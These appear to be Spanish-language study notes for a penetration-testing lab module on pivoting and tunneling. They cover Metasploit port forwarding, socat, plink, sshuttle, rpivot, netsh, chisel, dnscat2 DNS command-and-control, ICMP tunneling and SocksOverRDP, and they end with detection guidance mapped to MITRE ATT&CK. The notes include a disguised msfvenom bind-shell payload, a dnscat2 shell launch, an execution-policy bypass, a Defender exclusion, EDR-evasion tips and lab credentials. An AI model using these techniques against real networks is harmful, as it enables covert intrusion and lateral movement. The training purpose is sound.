use post/multi/manage/autoroute 
set SESSION 1 
set SUBNET 172.16.5.0 
run # Alternativa desde meterpreter: run autoroute -s 172.16.5.0/23
```

Escanea el puerto 3389 de Windows a través del túnel. Confirma que RDP está abierto en el target interno.

```shell
proxychains nmap 172.16.5.19 -p3389 -sT -v -Pn
```

Meterpreter abre el puerto 3300 en Kali. Cualquier conexión a localhost:3300 se reenvía automáticamente a 172.16.5.19:3389 por el túnel.

```shell
portfwd add -l 3300 -p 3389 -r 172.16.5.19
```

Abre sesión RDP al Windows a través del port forward. xfreerdp cree que habla con localhost pero en realidad llega a 172.16.5.19.

```shell
xfreerdp /v:localhost:3300 /u:victor /p:pass@123
```

![Metasploit](src/12_src/12_metasploit1.png)

![Metasploit](src/12_src/12_metasploit2.png)

>[!Importante] 

Para mas detalle consultar el diagrama completo en: [Laboratorio](src/12_MeterpreterTunnelingLab.html)
# Socat Redirection con Bind Shell

**Idea general:** es la contraparte del reverse shell redirector, pero con la dirección de la conexión invertida.

- **Reverse shell redirector:** el Windows se conecta hacia afuera, y socat en el pivote reenvía ese tráfico hacia tu atacante.
- **Bind shell redirector:** el Windows **escucha** en un puerto (no se conecta a nadie), y tú necesitas alcanzarlo desde fuera. Como no puedes llegar directo a esa IP interna, socat en el pivote (Ubuntu) actúa de intermediario.

### Los tres pasos del ejemplo

### Generar el payload bind en el atacante:

```shell
msfvenom -p windows/x64/meterpreter/bind_tcp -f exe -o backupjob.exe LPORT=8443
```

Crea un `.exe` que, al ejecutarse en el Windows, abrirá un listener local en el puerto `8443` y esperará una conexión entrante.

### Levantar el redirector socat en el pivote (Ubuntu):

```bash
socat TCP4-LISTEN:8080,fork TCP4:172.16.5.19:8443
```

Escucha en `8080` (alcanzable desde tu atacante) y reenvía todo lo que llegue ahí hacia `172.16.5.19:8443` (el Windows, en la red interna).

### Configurar el bind handler en Metasploit (en el atacante):

```shell
use exploit/multi/handler
set payload windows/x64/meterpreter/bind_tcp
set RHOST 10.129.202.64   # la IP del pivote, no la del Windows
set LPORT 8080            # el puerto del socat, no el 8443 real
run
```

### FLUJO COMPLETO

```shell
[Metasploit handler] ──conecta──► [Ubuntu:8080 socat] ──reenvía──► [Windows:8443 bind shell]
```
# SSH for Windows: plink.exe

### Contexto: cuándo se usa esto

Dos escenarios posibles:

1. **Windows comprometido como pivote**, donde no puedes subir tus propias herramientas sin exponerte — usas _living off the land_: si ya tiene PuTTY instalado (o lo encuentras en un file share), usas `plink.exe` (que viene con PuTTY) en vez de instalar SSH tuyo.
2. **Windows como tu propio host de ataque**, en vez de Linux — ahí no tienes `ssh -D` nativo (antes de 2018 Windows no traía cliente SSH), así que Plink es el equivalente.

### El flujo completo

```
[Atacante Windows] ──plink.exe (SSH -D)──► [Pivote: Ubuntu] ──► [Red interna 172.16.5.x]
      │
      └─ Proxifier redirige mstsc.exe hacia el SOCKS local
```

**Paso 1 — Levantar el SOCKS dinámico desde Windows con Plink**

cmd

```cmd
plink -ssh -D 9050 ubuntu@10.129.15.50
```

- `plink`: el binario, equivalente a `ssh` pero para Windows (parte de PuTTY).
- `-ssh`: fuerza el protocolo SSH (Plink también soporta telnet/rlogin, hay que ser explícito).
- `-D 9050`: igual que en Linux — forward dinámico, abre un proxy SOCKS escuchando en el puerto `9050` de la propia máquina Windows.
- `ubuntu@10.129.15.50`: el host pivote al que te autenticas.

Esto establece la sesión SSH cifrada entre el Windows atacante y el pivote, exactamente con el mismo mecanismo que vimos en Linux (canales `direct-tcpip` dentro del túnel).

**Paso 2 — El problema: la mayoría de las apps de Windows no saben usar SOCKS directamente**

En Linux resolvías esto con `proxychains`, que intercepta las llamadas de socket de cualquier programa. Windows no tiene un equivalente tan simple a nivel de sistema, así que aquí entra **Proxifier**.

**Paso 3 — Configurar Proxifier**

Proxifier crea un “red tunelizada” para aplicaciones de escritorio, forzándolas a pasar su tráfico por un proxy SOCKS/HTTPS. Configuras un perfil apuntando a:

```
SOCKS server: 127.0.0.1
Port: 9050
```

Esto le dice a Proxifier: “cualquier tráfico que yo decida redirigir, mándalo por el SOCKS que Plink ya levantó”.

**Paso 4 — Lanzar la herramienta final a través del túnel**

Con Proxifier activo, corres `mstsc.exe` (el cliente RDP nativo de Windows) normalmente. Proxifier intercepta su tráfico de red y lo empuja por el SOCKS en `127.0.0.1:9050`, que a su vez va por el túnel SSH hasta el pivote, que reenvía la conexión real hacia el host interno con RDP habilitado.

![Diagram showing network setup: Windows (10.10.15.5) forwards remote port 8080 to local port 80 using Plink SSH Client. Stark SOCKS Listener on port 9050 forwards packets. Victim Server (Ubuntu) and Victim Server (Windows A) with RDP Service at 172.16.5.19.](https://cdn.services-k8s.prod.aws.htb.systems/content/modules/158/66-1.png)

# SSH Pivoting with Sshuttle

**Sshuttle** es una herramienta escrita en Python que logra el mismo objetivo que el combo `ssh -D` + `proxychains`, pero de una forma distinta y más transparente: en vez de interceptar las llamadas de socket de cada programa (como hace `proxychains` con `LD_PRELOAD`), **modifica las reglas de `iptables`** de tu propia máquina para redirigir automáticamente _todo_ el tráfico destinado a una subred específica, a través de un túnel SSH hacia el host pivote.
### La ventaja clave: no necesitas anteponer nada

Con `proxychains`, cada comando lo tenías que escribir como:

```shell
proxychains nmap ...
```
## Instalación

```shell
sudo apt-get install sshuttle
```
## Levantar el túnel

```shell
sudo sshuttle -r ubuntu@10.129.202.64 172.16.5.0/23 -v
```

- `sudo`: **necesario**, porque `sshuttle` tiene que modificar las reglas de `iptables` del sistema, algo que requiere privilegios de root.
- `-r ubuntu@10.129.202.64`: especifica el host **remoto** (el pivote) y el usuario con el que te autenticas por SSH. Internamente, `sshuttle` crea la conexión SSH por ti.
- `172.16.5.0/23`: la subred que quieres que se enrute a través del pivote. Todo el tráfico de tu máquina dirigido a ese rango pasará por el túnel.
- `-v`: modo verbose, para ver el detalle de lo que está haciendo (las reglas de iptables, el estado de la conexión, etc.).
## Tracking SSHUTTLE

Los pasos que ejecuta:

1. **Arranca el firewall manager** (`fw:`), que define el método de redirección — aquí usa `nat` (uno de varios métodos soportados, junto con `nft` o `tproxy` en versiones más nuevas).
2. **Define qué redirigir y qué excluir:**
    - Redirige: `172.16.5.0/32` — es decir, la subred que indicaste.
    - Excluye explícitamente: `127.0.0.1/32` e `::1/128` (loopback), para no interferir con tu propio tráfico local.
3. **Abre un TCP redirector local** en el puerto `12300` (tanto en IPv4 como IPv6), que es el puerto interno al que `iptables` reenvía el tráfico capturado.
4. **Se conecta al servidor por SSH** (te pide la contraseña del usuario `ubuntu`), y sube su componente servidor en Python al pivote.
5. **Configura las reglas de `iptables` en tu máquina**, que son el corazón de la técnica:

```
iptables -w -t nat -N sshuttle-12300
iptables -w -t nat -I OUTPUT 1 -j sshuttle-12300
iptables -w -t nat -I PREROUTING 1 -j sshuttle-12300
iptables -w -t nat -A sshuttle-12300 -j REDIRECT --dest 172.16.5.0/32 -p tcp --to-ports 12300
```
## Usar cualquier herramienta normalmente

```shell
sudo nmap -v -A -sT -p3389 172.16.5.19 -Pn
```
# Web Server Pivoting with Rpivot

>[!Warning]
>Esta herramienta puede estar obsoleta debido al uso de `python2`.

[Rpivot](https://github.com/klsecservices/rpivot) is a reverse SOCKS proxy tool written in Python2 for SOCKS tunneling.

>[!Important]
>Se usa cuando el host interno **sí puede salir** a internet (tráfico saliente permitido), pero **nadie puede entrar** hacia él desde fuera (firewall bloqueando todo lo entrante, NAT sin puerto expuesto, etc.). Es el caso típico de un servidor web interno de una organización, donde el firewall permite salida pero no entrada.

```shell
git clone https://github.com/klsecservices/rpivot.git
```
## Levantar el servidor en tu atacante

```shell
python2 server.py --proxy-port 9050 --server-port 9999 --server-ip 0.0.0.0
```

- `python2`: Rpivot está escrito en Python 2, no 3 — detalle importante porque Python 2 ya está deprecado y puede que necesites instalarlo aparte.
- `--server-ip 0.0.0.0`: escucha en todas las interfaces de tu atacante.
- `--server-port 9999`: el puerto donde **espera la conexión entrante del cliente** (el pivote se conectará aquí).
- `--proxy-port 9050`: el puerto donde, una vez conectado el cliente, se expone el **proxy SOCKS** utilizable localmente — exactamente el mismo rol que jugaba el `9050` de `ssh -D`.

En este momento, tu atacante está en modo escucha, esperando que algo se conecte al puerto 9999.
## Llevar la herramienta al host interno

```shell
scp -r rpivot ubuntu@<IP del objetivo>:/home/ubuntu/
```

Como Rpivot no es nativo del sistema (a diferencia de Plink en un Windows con PuTTY), tienes que **subir físicamente la carpeta** al host que va a servir de pivote, usando SCP sobre la conexión SSH que ya tienes.
## Ejecutar el cliente en el pivote

```shell
python2 client.py --server-ip 10.10.14.18 --server-port 9999
```
 
- `--server-ip 10.10.14.18`: la IP de tu atacante (no la del pivote — aquí el pivote es quien marca hacia ti).
- `--server-port 9999`: el mismo puerto que dejaste escuchando en el paso 2.

El mensaje `Backconnecting to server 10.10.14.18 port 9999` confirma que el pivote está **iniciando la conexión saliente** hacia tu atacante — de ahí el "back" en "backconnecting", mismo concepto que una reverse shell.
## Usar el proxy resultante

```shell
proxychains firefox-esr 172.16.5.135:80
```
### Variante: cuando hay un proxy HTTP con autenticación NTLM en el medio

Algunas organizaciones no permiten salida directa a internet — todo el tráfico saliente tiene que pasar por un **proxy HTTP corporativo** que exige autenticación NTLM contra el Domain Controller. Para ese escenario, Rpivot soporta autenticarse contra ese proxy antes de hacer el backconnect:

```shell
python client.py --server-ip <IP del server rpivot> --server-port 8080 \
  --ntlm-proxy-ip <IP del proxy NTLM> --ntlm-proxy-port 8081 \
  --domain <dominio> --username <usuario> --password <contraseña>
```

Esto es relevante porque muchas redes empresariales no permiten _ninguna_ conexión saliente directa — solo permiten salir a través de su propio proxy autenticado, así que Rpivot necesita saber hablar ese protocolo intermedio para poder completar el backconnect.
# Port Forwarding with Windows Netsh

`netsh` es una herramienta nativa de Windows (viene preinstalada, no hay que subir nada) para configuración de red: rutas, firewall, proxies, y lo que nos interesa — **port forwarding estático**, usando el subcomando `interface portproxy`.

Es el equivalente directo de `ssh -L`, pero **sin necesitar SSH en absoluto** — útil cuando comprometiste un Windows que no tiene PuTTY/Plink ni ningún cliente SSH, pero sí tienes privilegios para ejecutar comandos ahí.
## Escenario

Comprometiste la estación de trabajo de un admin de TI (`10.129.15.150` / `172.16.5.19` — dos interfaces, típico host pivote dual-homed), por ejemplo vía phishing. Quieres llegar a un servidor RDP (`172.16.5.25:3389`) que solo es visible desde la red interna donde vive esa workstation.

```txt
[Atacante] ──RDP a 10.129.15.150:8080──► [Workstation pivote] ──reenvía──► [172.16.5.25:3389]
```
## Comando

```shell
netsh.exe interface portproxy add v4tov4 listenport=8080 listenaddress=10.129.15.150 connectport=3389 connectaddress=172.16.5.25
```

- `interface portproxy add`: agrega una regla de reenvío de puertos.
- `v4tov4`: indica que el reenvío es de IPv4 a IPv4 (también existen `v4tov6`, `v6tov4`, `v6tov6` si necesitas mezclar protocolos).
- `listenport=8080` / `listenaddress=10.129.15.150`: dónde escucha — el puerto y la IP (la interfaz externa, alcanzable por ti) del propio host pivote.
- `connectport=3389` / `connectaddress=172.16.5.25`: el destino real al que reenvía — el RDP del servidor interno.
## Verificación

```shell
netsh.exe interface portproxy show v4tov4
```

Te lista las reglas activas, confirmando que todo lo que llegue a `10.129.15.150:8080` se reenviará hacia `172.16.5.25:3389`.
## Uso final

Desde tu atacante, conectas tu cliente RDP directo al puerto del pivote:

```shell
xfreerdp /v:10.129.15.150:8080
```
## Quitarlo

```powershell
netsh.exe interface portproxy delete v4tov4 listenport=8080 listenaddress=10.129.15.150
```
### Using the concepts covered in this section, take control of the DC (172.16.5.19) using xfreerdp by pivoting through the Windows 10 target host. Submit the approved contact's name found inside the "VendorContacts.txt" file located in the "Approved Vendors" folder on Victor's desktop (victor's credentials: victor:pass@123) . (Format: 1 space, not case-sensitive)

# DNS Tunneling with DNScat2

>[!Important]
>Cuando el firewall bloquea casi todo, pero el DNS (puerto 53) siempre esta permitido
## Flujo general

En vez de pedir resolución de nombres real, **mete datos arbitrarios dentro de registros DNS tipo TXT**, creando un canal de **Command & Control (C2) cifrado** que viaja disfrazado de tráfico DNS legítimo. Es una técnica de **exfiltración/tunneling extremadamente sigilosa**, porque muchos firewalls que sí inspeccionan y bloquean HTTPS sospechoso dejan pasar el DNS sin cuestionarlo.

```txt
[Windows objetivo] ──consultas DNS "falsas" (TXT)──► [DNS local corporativo] ──► [Servidor dnscat2 (tu atacante)]
```
El DNS local de la organización cree que está resolviendo nombres normales, pero en realidad está actuando de intermediario inconsciente para tu canal C2.
## Preparar el servidor en tu atacante

```shell
git clone https://github.com/iagox86/dnscat2.git
cd dnscat2/server/
sudo gem install bundler
sudo bundle install
```
## Levantar el servidor

```shell
sudo ruby dnscat2.rb --dns host=10.10.14.18,port=53,domain=ayelaldo.local --no-cache
```

>[!Important]
>`host=` es la **IP de tu propio atacante** (donde corre este servidor dnscat2), no la IP del DNS real del objetivo. `domain=` es un **nombre arbitrario que tu elijes**, no algo que haya que sacar del entorno victima — solo tiene que coincidir con el que uses despues en el cliente.

>[!Note]
>**Modo directo (sin DNS real de por medio):** el cliente conecta por UDP/53 directo a tu IP (`-DNSserver <IP_atacante>`), sin que ningun DNS real resuelva nada. Es el modo usado en labs de HTB, donde hay conectividad directa entre el objetivo y tu maquina.
>
>**Modo con delegacion NS real:** para un engagement real a traves de internet, donde el objetivo solo puede salir por su DNS corporativo (no te alcanza por UDP/53 directo), necesitas un dominio propio con un registro NS que delegue un subdominio hacia tu servidor dnscat2. Asi, cuando el cliente pregunta por ese subdominio, el DNS del objetivo reenvia la consulta en cascada hasta llegar a tu servidor, sin que el firewall vea nada raro mas que trafico DNS saliente normal.
## El cliente en el Windows objetivo

Para no depender de compilar el cliente nativo de dnscat2, se usa **dnscat2-powershell**, una reimplementación en PowerShell compatible:

```bash
git clone https://github.com/lukebaggett/dnscat2-powershell.git
```

>[!Important]
>Transfieres `dnscat2.ps1` al objetivo (por el medio que tengas: SMB, HTTP, lo que sea) y lo importas:

>[!Note]
>Antes de importar cualquier script `.ps1` de terceros en Windows, casi siempre hace falta este paso previo, porque la politica de ejecucion por defecto bloquea scripts no firmados:

```powershell
Set-ExecutionPolicy -Scope Process -ExecutionPolicy Bypass
Import-Module .\dnscat2.ps1
```
### Inicio de conexión

```powershell
Start-Dnscat2 -DNSserver 10.10.14.18 -Domain inlanefreight.local -PreSharedSecret 0ec04a91cd1e963f8c03ca499d589d21 -Exec cmd
```
 
- `-DNSserver`: la IP de tu servidor dnscat2 (si puedes contactarlo directo por UDP 53; si no, el tráfico pasaría primero por el DNS corporativo real, que a su vez reenvía hacia tu dominio autoritativo).
- `-Domain`: el dominio que configuraste del lado del servidor, necesario para que las consultas DNS lleguen correctamente enrutadas hasta tu servidor (en vez de conectar directo por IP).
- `-PreSharedSecret`: la clave generada en el paso 2 — **crítico**: sin ella la sesión no se cifra ni se verifica.
- `-Exec cmd`: le dice al cliente que, una vez establecido el túnel, abra inmediatamente una sesión de línea de comandos (`cmd.exe`) a través de él.
### Confirmación de la sesión

```
Session 1 Security: ENCRYPTED AND VERIFIED!
```

Esto confirma que el secreto compartido coincidió en ambos lados — la sesión está cifrada y autenticada, no es solo un canal DNS en claro.
### Interactuar con la sesión desde la consola de dnscat2

```
dnscat2> ?          # lista comandos disponibles (echo, kill, set, start, stop, tunnels, window, etc.)
dnscat2> window -i 1   # entra a la sesión interactiva número 1
```

Una vez dentro, cualquier cosa que escribas se envía **tal cual** al cliente Windows, y su salida se muestra en tu pantalla — es efectivamente una shell interactiva (`C:\Windows\system32>`), pero todo el tráfico de ida y vuelta viaja empaquetado dentro de registros DNS TXT.
## Exercise

```shell
# === SERVIDOR (atacante) ===

git clone https://github.com/iagox86/dnscat2.git
cd dnscat2/server/
sudo gem install bundler
sudo bundle install

sudo ruby dnscat2.rb --dns host=10.10.15.169,port=53,domain=ayelaldo.local --no-cache

# === CLIENTE (Windows objetivo) ===

git clone https://github.com/lukebaggett/dnscat2-powershell.git
# transferir dnscat2.ps1 al objetivo

Set-ExecutionPolicy -Scope Process -ExecutionPolicy Bypass
Import-Module .\dnscat2.ps1

Start-Dnscat2 -DNSserver 10.10.15.169 -Domain ayelaldo.local -PreSharedSecret 2a943792a00331c8ec985147326de16e -Exec cmd

# === INTERACTUAR (consola dnscat2, lado servidor) ===

?
window -i 1
```
# SOCKS5 Tunneling with Chisel

**Chisel** logra el mismo resultado que `ssh -D` + `proxychains` (un proxy SOCKS5 hacia la red interna), pero sin necesitar un **servidor SSH real** en el pivote. Es un binario autónomo escrito en Go que tuneliza TCP/UDP sobre HTTP, asegurado con SSH por debajo — útil cuando el pivote no tiene (o no quieres usar) un servicio SSH expuesto.
## Compilar el binario en el atacante

```shell
git clone https://github.com/jpillora/chisel.git
cd chisel
CGO_ENABLED=0 go build -o chisel
```

>[!Important]
>`CGO_ENABLED=0` es **critico**: fuerza un binario completamente estatico. Si compilas con CGo activado (el default), el binario queda linkeado contra la `glibc` de tu propio sistema, y al ejecutarlo en el pivote puede fallar con `version GLIBC_x.xx not found` si el pivote tiene una version de glibc distinta (mas vieja, tipicamente). Verifica la version de glibc del pivote con:
>```shell
>ldd --version
>```

>[!Note]
>**Alternativa si no puedes recompilar:** usa un binario **prebuilt** de una version anterior desde la seccion *Releases* del repo de GitHub de Chisel, compilado contra una glibc mas antigua y por tanto mas compatible con pivotes viejos.
>
>**Cliente y servidor deben ser exactamente la misma version de Chisel.** Si al ejecutar en el objetivo da error de protocolo/compatibilidad, prueba con otra version en ambos lados.
## Transferir el binario al pivote

```shell
scp chisel ubuntu@10.129.202.64:~/
```

>[!Warning]
>Antes de subir el binario a un objetivo real, conviene considerar su **tamano**: no solo por rendimiento, tambien porque un binario mas chico llama menos la atencion de EDR/analisis forense. Recursos recomendados sobre esto: el post de Oxdf *"Tunneling with Chisel and SSF"* y el walkthrough de IppSec de la maquina **Reddish** (minuto 24:29), donde explica como reducir el tamano del binario.
## Modo normal (puedes alcanzar al pivote desde afuera)

El servidor corre en el pivote y escucha; el cliente, en tu atacante, se conecta hacia el.
#### Servidor, en el pivote

```shell
./chisel server -v -p 1234 --socks5
```
#### Cliente, en el atacante

```shell
./chisel client -v 10.129.202.64:1234 socks
```
## Modo reverse (el firewall bloquea conexiones entrantes hacia el pivote)

Cuando no puedes alcanzar al pivote desde afuera (NAT, firewall restrictivo), invertimos los roles: el servidor pasa a correr en tu atacante (escuchando pasivamente) y el cliente, en el pivote, es quien **inicia la conexion saliente** hacia ti.
#### Servidor, ahora en el atacante

```shell
sudo ./chisel server --reverse -v -p 1234 --socks5
```
#### Cliente, en el pivote

```shell
./chisel client -v 10.10.14.18:1234 R:socks
```

>[!Important]
>El flag **R:** antes de `socks` es lo que invierte la direccion del tunel: sin el, el cliente pediria un socks normal (saliente desde el, hacia donde el decida). Con `R:socks`, el cliente le dice al servidor "abre tu SOCKS5 del lado tuyo (atacante), y yo (pivote) te sirvo de transporte" — exactamente el mismo concepto que un `ssh -R` pero sin SSH real de por medio.
## Configurar proxychains (en ambos modos)

```shell
# al final de /etc/proxychains.conf
socks5 127.0.0.1 1080
```
## Verificar y usar

```shell
tail -f /etc/proxychains.conf

proxychains xfreerdp /v:172.16.5.19 /u:victor /p:pass@123
```
# ICMP Tunneling with Ptunnel-ng

>[!Important]
>Escenario mas restrictivo de todos: el firewall bloquea practicamente todo el trafico saliente **excepto ping**. Ptunnel-ng encapsula trafico arbitrario dentro de paquetes **ICMP echo request/response**. El host comprometido manda sus datos reales disfrazados como pings normales hacia un servidor externo que los desempaqueta.

>[!Warning]
>Herramienta inestable, al menos mientras la probaba.

## Instalacion / compilacion (en el atacante)

Siempre se compila en el atacante, **nunca en el pivote** (ver troubleshooting mas abajo sobre por que).

```shell
git clone https://github.com/utoni/ptunnel-ng.git
cd ptunnel-ng
sudo apt install automake autoconf -y
```

### Build estatico (recomendado, para evitar depender de las librerias del pivote)

```shell
make clean
LDFLAGS="-static" ./configure --enable-static
make -j4 all
```

### Verificar que quedo estatico antes de transferir

```shell
file src/ptunnel-ng
ldd src/ptunnel-ng
# Debe decir "statically linked" / "not a dynamic executable"
```

## Transferir el binario al pivote

Solo el binario, no hace falta la carpeta completa ni archivos sueltos de dependencias, porque el estatico ya las lleva incrustadas.

```shell
scp src/ptunnel-ng ubuntu@<IP_PIVOTE>:~/
```

## Levantar el servidor en el pivote

```shell
sudo ./ptunnel-ng -r<IP_PIVOTE> -R22
```

## Conectar desde el atacante

```shell
sudo ./ptunnel-ng -p<IP_PIVOTE> -l2222 -r<IP_PIVOTE> -R22
```

## Usar el tunel con SSH

```shell
ssh -p2222 -lubuntu 127.0.0.1
```

### Encadenar forward dinamico sobre el tunel ICMP ya establecido

```shell
ssh -D 9050 -p2222 -lubuntu 127.0.0.1
```

Configurar proxychains como siempre y usar cualquier herramienta a traves del tunel:

```shell
proxychains nmap -sV -sT <IP_interna> -p<puerto>
```

## Troubleshooting

Errores y obstaculos reales encontrados al hacer esto:

1. **Error al ejecutar en el pivote por incompatibilidad de glibc** — binario dinamico compilado en un sistema con librerias distintas a las del pivote. Solucion: compilar estatico en el atacante, no en el pivote.

2. **"autoheader: command not found"** si se intenta compilar directamente en el pivote (en vez de transferir ya compilado) — falta el paquete `autoconf` (que provee `autoheader`, requiere tambien `m4` y Perl). Solucion: `sudo apt install autoconf automake -y`.
   >[!Note]
   >Compilar en el propio pivote no es ideal en un engagement real: requiere salida a internet para instalar paquetes y deja herramientas de desarrollo instaladas como huella innecesaria. Mejor compilar en el atacante y transferir solo el binario.

3. **El metodo sugerido de editar `autogen.sh` con `sed` para forzar el build estatico puede fallar en silencio** (el sed no modifica la linea esperada por diferencias de comillas/escapes al copiar el comando). Verificar siempre con `tail -5 autogen.sh` que el cambio realmente se aplico antes de confiar en que el build fue estatico. Si fallo, dos alternativas:
   - (a) editar manualmente esa ultima linea con un editor de texto.
   - (b) ignorar `autogen.sh` por completo y correr `make clean` / `./configure --enable-static LDFLAGS="-static"` / `make -j4 all` directamente a mano — esta segunda opcion es la mas confiable.

4. **Si tras forzar `-static` el binario sigue saliendo dinamico** (confirmarlo con `ldd`, que no debe listar ninguna libreria), puede faltar la version estatica (`.a`) de alguna dependencia como OpenSSL/zlib/zstd. Solucion:
   ```shell
   sudo apt install libssl-dev zlib1g-dev libzstd-dev -y
   ```
   y recompilar.

5. Un warning de `libselinux.so.1: no version information available` al arrancar el servidor en el pivote es **inofensivo**, no detiene la ejecucion — no confundirlo con un error fatal.

### Tip de verificacion

Ambos lados (cliente y servidor) de ptunnel-ng muestran estadisticas de sesion (I/O, ICMP I/O/R, Loss %) que sirven para confirmar que el trafico realmente esta viajando dentro de paquetes ICMP y no como TCP plano. Para una confirmacion mas rigurosa, comparar con Wireshark una conexion SSH normal (trafico TCP/SSHv2 visible) contra la misma conexion por el tunel ICMP (solo se ve trafico ICMP, el contenido real queda oculto dentro del payload).
# RDP and SOCKS Tunneling with SocksOverRDP

>[!Important]
>SocksOverRDP abusa de los **Dynamic Virtual Channels (DVC)** del protocolo RDP — un mecanismo legitimo normalmente usado para compartir portapapeles o audio entre cliente y sesion remota — para tunelizar paquetes SOCKS arbitrarios. Sirve especificamente cuando el entorno es puramente Windows y no hay forma de usar SSH para pivotar.

>[!Warning]
>Requisito obligatorio: esta tecnica SOLO funciona si el atacante usa `mstsc.exe` (el cliente RDP nativo de Microsoft) como su propio cliente de conexion — el plugin de DVC se integra con la arquitectura de `mstsc.exe` especificamente, no existe equivalente en `xfreerdp` (Linux). Por lo tanto, el atacante necesita tener acceso a un Windows propio para ejecutar esta tecnica, a diferencia de SSH/Chisel/Sshuttle/Dnscat2/Ptunnel-ng que si funcionan desde Linux.

## Escenario (cadena de tres maquinas)

```txt
[Atacante Windows] --RDP + SOCKS por DVC--> [172.16.5.19: foothold] --SocksOverRDP-Server--> [172.16.6.155: objetivo final]
```

## Binarios necesarios (descargar en el atacante)

1. **SocksOverRDP x64 Binaries**: https://github.com/nccgroup/SocksOverRDP/releases
2. **Proxifier Portable** (ProxifierPE.zip): https://www.proxifier.com/download/#win-tab

>[!Note]
>Windows Defender puede borrar el zip de SocksOverRDP al descargarlo por ser detectado como herramienta ofensiva. Solucion: agregar una exclusion de carpeta especifica (no desactivar Defender por completo) antes de descargarlo:
>```powershell
>Add-MpPreference -ExclusionPath "C:\ruta\a\la\carpeta"
>```

## Cargar el plugin (en el atacante, Windows)

```cmd
regsvr32.exe SocksOverRDP-Plugin.dll
```

## Conectar por RDP con el plugin activo

```cmd
mstsc.exe
```

Conectando a `172.16.5.19` con credenciales (ej. `victor:pass@123`) — debe aparecer el aviso de que SocksOverRDP esta habilitado, escuchando en `127.0.0.1:1080`.

## Arrancar el servidor en el segundo salto (foothold)

Con privilegios de administrador:

```cmd
SocksOverRDP-Server.exe
```

## Verificar que el SOCKS quedo activo

```cmd
netstat -antb | findstr 1080
```

```
TCP    127.0.0.1:1080         0.0.0.0:0              LISTENING
```

## Encadenar hacia el objetivo final

Configurar **Proxifier** para redirigir todo el trafico hacia `127.0.0.1:1080`, y luego correr `mstsc.exe` de nuevo apuntando al objetivo final (`172.16.6.155`) — ese trafico se intercepta por Proxifier, viaja por el DVC de la sesion RDP original, y `SocksOverRDP-Server.exe` lo enruta hacia la red donde vive el objetivo final.

## Ajuste de rendimiento

Relevante por los multiples saltos encadenados (RDP -> DVC -> SOCKS -> otro RDP):

```
mstsc.exe -> pestana "Experience" -> Performance: "Modem"
```

Reduce efectos visuales, wallpaper y animaciones, para priorizar ancho de banda sobre fidelidad visual.

## Notas, tips y advertencias

- **Proxifier es software de pago**, pero se instala en la maquina del ATACANTE (su propio kit de herramientas), nunca en la victima — existe version de prueba gratuita de 31 dias y version portable, suficiente para la duracion tipica de un engagement.
- Para probar esta tecnica en un laboratorio personal sin tener una maquina Windows dedicada: usar las **VMs de evaluacion gratuitas de Microsoft (90 dias)** desde https://developer.microsoft.com/en-us/windows/downloads/virtual-machines/, configuradas con recursos minimos (3-4GB RAM, 2 CPU, efectos visuales desactivados) para no afectar el rendimiento del host.
- Windows Defender puede marcar el zip de SocksOverRDP como herramienta ofensiva al descargarlo (ver exclusion de Defender arriba).
- **Tomar un snapshot de la VM antes de instalar las herramientas**, para poder revertir rapido si algo sale mal o se quiere repetir la prueba desde cero.
# Detection & Prevention
## Setting a Baseline

Antes de detectar anomalías hay que documentar qué es "normal". Auditar periódicamente (cada pocos meses o al menos anual):

- Registros DNS, backups de dispositivos de red, configuraciones DHCP
- Inventario completo de aplicaciones
- Lista de todos los hosts empresariales y su ubicación
- Usuarios con permisos elevados
- **Lista de hosts dual-homed** (más de una interfaz de red) — directamente relevante porque es el patrón que se explota en pivoting
- Diagrama de red visual actualizado (herramientas: Netbrain, diagrams.net)

## Personas, Procesos y Tecnología

**Personas:** el usuario suele ser el eslabón más débil. MFA (algo que tienes + algo que sabes + algo que eres + ubicación) especialmente en cuentas administrativas. Concientización continua.

>[!Example]
>Caso BYOD: un empleado usando su equipo personal con malware (p. ej. de un torrent) puede convertirse en el vector de pivoting hacia la red corporativa si se conecta a la red de la oficina.

**Procesos:** políticas de monitoreo/gestión de activos, auditorías de hosts, control de acceso (alta/baja de cuentas), gold images para aprovisionar equipos, change management (quién hizo qué y cuándo).

**Tecnología:** revisión periódica de misconfiguraciones y amenazas emergentes; parchar o mitigar con criterio de riesgo aceptado (balance del triángulo CIA).

## Perímetro hacia adentro (ejercicio mental)

**Preguntas clave externas:** qué se protege, qué es el perímetro, qué está expuesto a Internet, cómo detectar/alertar a tiempo, confianzas con terceros, mecanismos de autenticación usados, si hay gestión Out-of-Band (OOB), si existe plan de Disaster Recovery.

**Preguntas clave internas:** hosts expuestos a Internet en DMZ y bien hardenizados, uso de IDS/IPS, segmentación por equipos/redes de producción vs. gestión, correlación de logs (SIEM), IDS/IPS a nivel host.

## Mapeo MITRE ATT&CK

>[!Important]
>Tabla importante para el examen.

| TTP | MITRE Tag | Mitigación clave |
|---|---|---|
| External Remote Services | T1133 | Firewall de segmentación del perímetro; bloquear tráfico interno saliente no autorizado hacia internet; requerir VPN/ubicación lógica dentro de la red antes de dar acceso a servicios internos |
| Remote Services | T1021 | MFA en SSH/RDP; limitar qué cuentas tienen acceso remoto y separar funciones; exponer gestión de infraestructura (routers/switches) solo por red Out-of-Band (OOB) |
| Use of Non-Standard Ports | T1571 | Baseline de puertos/protocolos normales del entorno; IDS/IPS para detectar HTTP/HTTPS corriendo en puertos atípicos (ej. 444 en vez de 443) |
| Protocol Tunneling | T1572 | Bloquear resolución DNS saliente no autorizada (solo permitir hacia el DNS server propio); monitorear *beaconing* — patrones periódicos de tráfico incluso cifrado, típico de canales C2 |
| Proxy Use | T1090 | Allowlist de dominios/IPs permitidos en vez de solo blocklist; conocimiento profundo del netflow normal del entorno |
| LOTL (Living Off The Land) | N/A | Baseline de comportamiento normal de usuarios/red; EDR/AV bien configurado; SIEM correlacionando logs de host + infraestructura |
# Pivoting with Ligolo-ng

## Concepto

Herramienta de pivoting/tunneling escrita en Go que reemplaza el modelo SOCKS+proxychains por una **interfaz TUN real** respaldada por una pila de red userland (gVisor) en la máquina atacante. En vez de interceptar llamadas `connect()` vía `LD_PRELOAD` (como proxychains), el kernel del atacante ve la red interna como ruteable de forma nativa a través de una interfaz virtual — por eso soporta TCP, UDP e ICMP real (ping funciona), y herramientas como nmap corren "normal" sin el prefijo `proxychains`.

>[!Warning]
>**Limitación importante:** aunque se pueda correr `nmap -sS`, el *agente* no tiene privilegios para reenviar paquetes crudos — cualquier SYN scan se traduce en un `connect()` real de 3-way handshake en el extremo del agente. Por eso se recomienda usar `--unprivileged` y `-PE` con nmap para evitar falsos positivos, y preferir `-sT` explícito en vez de pelear con `-sS`.

## Instalación / Compilación

